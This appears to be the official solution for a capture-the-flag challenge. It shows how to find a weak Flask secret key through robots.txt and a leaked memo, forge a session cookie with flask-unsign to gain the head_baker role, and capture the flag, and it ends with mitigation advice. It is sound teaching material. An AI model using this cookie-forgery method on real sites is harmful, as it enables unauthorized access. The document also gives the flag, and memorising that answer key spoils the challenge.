# Cookie Jar - Official Solution

## Overview

This challenge exploits a weak Flask secret key to forge session cookies. Players must discover the secret key through OSINT-style enumeration, then use it to modify their session role from `customer` to `head_baker`.

---

## Vulnerability

**Type:** Insecure Session Management / Weak Secret Key

**Root Cause:** The Flask application uses a predictable secret key: `"snickerdoodle1987"`

This key is used to sign session cookies. With knowledge of the secret key, an attacker can:
1. Decode existing session cookies
2. Modify session data (specifically the `role` field)
3. Re-sign the cookie with the same secret key
4. Present the forged cookie to gain elevated privileges

---

## Solution Steps

### Step 1: Initial Enumeration

Visit the challenge at `http://localhost:5000`

Explore the site:
- **/** - Home page with bakery information
- **/menu** - Cookie menu (note the **Snickerdoodle** is marked as the signature cookie since 1987)
- **/jar** - Cookie jar page (returns 403 Forbidden with message "Only the head_baker may open the jar")

### Step 2: Discover robots.txt

Check `http://localhost:5000/robots.txt`:

```
User-agent: *
Disallow: /secret_recipes/
Disallow: /bakers_note.txt

# Please don't peek at our secret recipes!
```

This reveals a hidden endpoint: `/bakers_note.txt`

### Step 3: Read the Baker's Note

Visit `http://localhost:5000/bakers_note.txt`:

```
INTERNAL MEMO - BAKER STAFF ONLY
=====================================
Date: March 15, 2024
From: Head Baker Margaret
To: All Baking Staff

IMPORTANT SECURITY NOTICE:

I've noticed some of you are still using our signature cookie 
name and founding year as your passwords. This is NOT secure!

Please update your credentials immediately. We can't keep using
"snickerdoodle1987" for everything. That's literally our most 
famous recipe and the year we opened!

I'll be changing all the systems next month.

- Margaret

P.S. The cookie jar combination needs updating too.
```

**Key Information:**
- Signature cookie: Snickerdoodle
- Founding year: 1987
- Likely password/secret: `snickerdoodle1987`

### Step 4: Examine Current Session Cookie

Open browser DevTools and check cookies for the site. You'll find a cookie named `bakery_session` with a value like:

```
eyJyb2xlIjoiY3VzdG9tZXIifQ.Z3lHZA.xK8vL2wQ7hZGxY_N6rP4kF8mWjI
```

This is a Flask session cookie with the structure: `base64(payload).timestamp.signature`

The payload decodes to: `{"role":"customer"}`

### Step 5: Forge a New Session Cookie

Using the discovered secret key (`snickerdoodle1987`), forge a new session cookie with `role=head_baker`.

**Method 1: Using flask-unsign**

```bash
# Install flask-unsign
pip install flask-unsign

# Decode current cookie (optional verification)
flask-unsign --decode --cookie "eyJyb2xlIjoiY3VzdG9tZXIifQ.Z3lHZA.xK8vL2wQ7hZGxY_N6rP4kF8mWjI"

# Sign new cookie with head_baker role
flask-unsign --sign --cookie "{'role': 'head_baker'}" --secret "snickerdoodle1987"
```

**Method 2: Using Python Script**

See `solve.py` for a complete automated solution.

### Step 6: Use the Forged Cookie

Replace your `bakery_session` cookie with the forged one:

1. Open Browser DevTools → Application/Storage → Cookies
2. Find the `bakery_session` cookie
3. Replace its value with the forged cookie
4. Refresh the page or navigate to `/jar`

Alternatively, use curl:

```bash
curl -b "bakery_session=<forged_cookie>" http://localhost:5000/jar
```

### Step 7: Capture the Flag

The `/jar` endpoint now recognizes you as `head_baker` and displays the flag:

```
COOKIES{wh0_b4k3d_th1s_c00k13}
```

The page animates the jar opening with the lid flying off and the flag typing itself onto a recipe card.

---

## Automated Solution

Run the provided solve script:

```bash
python solve.py http://localhost:5000
```

This script will:
1. Visit the site and get a session cookie
2. Use the known secret key to forge a head_baker session
3. Request the `/jar` endpoint with the forged cookie
4. Extract and display the flag

---

## Mitigation

To prevent this vulnerability in production:

1. **Use Strong Secret Keys**: Generate cryptographically random secret keys
   ```python
   import secrets
   app.secret_key = secrets.token_hex(32)
   ```

2. **Store Secrets Securely**: Never hardcode secrets in source code
   - Use environment variables
   - Use secret management services (AWS Secrets Manager, HashiCorp Vault)
   - Keep secrets out of version control

3. **Rotate Keys Regularly**: Implement key rotation policies

4. **Use Additional Security Measures**:
   - Implement proper authentication (not just session roles)
   - Use HTTPS to prevent cookie interception
   - Set secure cookie flags (HttpOnly, Secure, SameSite)
   - Add rate limiting to prevent brute-force attacks
   - Consider using JWT with proper validation

5. **Don't Leak Information**: Remove hints like the baker's note in production

---

## Learning Objectives

Players learn:
- Web application enumeration techniques
- The importance of `robots.txt` reconnaissance
- How Flask session cookies work
- Cookie tampering and session forgery
- The critical importance of secret key security
- Using tools like `flask-unsign` for session manipulation

---

## Flag

`COOKIES{wh0_b4k3d_th1s_c00k13}`
